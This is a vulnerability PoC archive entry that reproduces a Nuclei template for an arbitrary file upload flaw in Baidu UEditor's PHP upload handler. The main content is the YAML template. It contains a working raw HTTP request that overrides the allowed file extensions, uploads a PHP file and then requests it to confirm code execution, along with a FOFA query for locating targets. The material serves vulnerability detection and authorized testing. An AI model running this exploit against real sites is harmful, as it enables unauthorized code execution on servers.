---
title: 'ueditor-arbitrary-file-upload: UEditor - PHP Arbitrary File Upload'
cve: ''
severity: 中危
type: ''
vendor: baidu
product: UEditor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ueditor-arbitrary-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/i3HbRKmr0-8YhmVVrjOzMEfG8-ECTIjBgfTsl2sgrst_iOrPpJUveSRyHwNmLLBkPJ8TDz40Oo6QNlMQQLPeeStMqvZ32ZA1XzZTe08
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ueditor-arbitrary-file-upload.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/12336
- https://nvd.nist.gov/vuln/detail/CVE-2024-41577
- https://www.dptech.com/index.php?m=content&c=index&a=show&catid=1691&id=1520
- https://nvd.nist.gov/vuln/detail/CVE-2024-7342
- https://www.sentinelone.com/vulnerability-database/cve-2025-29287/
- https://github.com/advisories/GHSA-3922-2r6r-r4fv
- https://vulmon.com/searchpage?q=ueditor
- https://www.exploit-db.com/exploits/35719
---

# ueditor-arbitrary-file-upload: UEditor - PHP Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/i3HbRKmr0-8YhmVVrjOzMEfG8-ECTIjBgfTsl2sgrst_iOrPpJUveSRyHwNmLLBkPJ8TDz40Oo6QNlMQQLPeeStMqvZ32ZA1XzZTe08) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：UEditor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Detects arbitrary file upload vulnerability in UEditor PHP by attempting to upload and execute a PHP file. This vulnerability allows remote attackers to upload arbitrary files including PHP files, potentially leading to remote code execution.

## PoC

```yaml
id: ueditor-arbitrary-file-upload

info:
  name: UEditor - PHP Arbitrary File Upload
  author: ChiragArtani
  severity: medium
  description: |
    Detects arbitrary file upload vulnerability in UEditor PHP  by attempting to upload and execute a PHP file. This vulnerability allows remote attackers to upload arbitrary files including PHP files, potentially leading to remote code execution.
  reference:
    - https://www.rescuetime.com/focus/url/https%3A%2F%2Fwww.cnblogs.com%2Fzhibing%2Fp%2F16893839.html%23_4
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-434
    cpe: cpe:2.3:a:baidu:ueditor:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    fofa-query: body="ueditor"
    vendor: baidu
    product: ueditor
  tags: ueditor,file-upload,rce,intrusive,vuln

variables:
  filename: "{{rand_base(5)}}"

http:
  - raw:
      - |
        POST /php/action_upload.php?action=uploadimage&CONFIG[imagePathFormat]=ueditor/php/upload/{{filename}}&CONFIG[imageMaxSize]=9999999&CONFIG[imageAllowFiles][]=.php&CONFIG[imageFieldName]={{filename}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryDMmqvK6b3ncX4xxA

        ------WebKitFormBoundaryDMmqvK6b3ncX4xxA
        Content-Disposition: form-data; name="{{filename}}"; filename="{{filename}}.php"
        Content-Type: application/octet-stream

        <?php
        phpinfo();
        ?>
        ------WebKitFormBoundaryDMmqvK6b3ncX4xxA--

      - |
        GET /php/upload/{{filename}}.php HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - "PHP Extension"
          - "PHP Version"
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: vuln_path
        regex:
          - "/ueditor/php/upload/{{filename}}\\.php"

      - type: regex
        part: body
        group: 1
        regex:
          - '>PHP Version <\/td><td class="v">([0-9.]+)'
# digest: 4a0a00473045022100957f056cb661fda24bbbb369b8273a20f1feab9e6c5bc68903e6a7a2ea5c864e02202b23f605d558fd3f392b81af9c1324c813405983bf6b9efdc0e9e9165c475e4a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ueditor-arbitrary-file-upload-ueditor-php-arbitrary-file-upload.yaml`](../../pocs/2025/2025_ueditor-arbitrary-file-upload-ueditor-php-arbitrary-file-upload.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ueditor-arbitrary-file-upload.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/12336
- https://nvd.nist.gov/vuln/detail/CVE-2024-41577
- https://www.dptech.com/index.php?m=content&c=index&a=show&catid=1691&id=1520
- https://nvd.nist.gov/vuln/detail/CVE-2024-7342
- https://www.sentinelone.com/vulnerability-database/cve-2025-29287/
- https://github.com/advisories/GHSA-3922-2r6r-r4fv
- https://vulmon.com/searchpage?q=ueditor
- https://www.exploit-db.com/exploits/35719
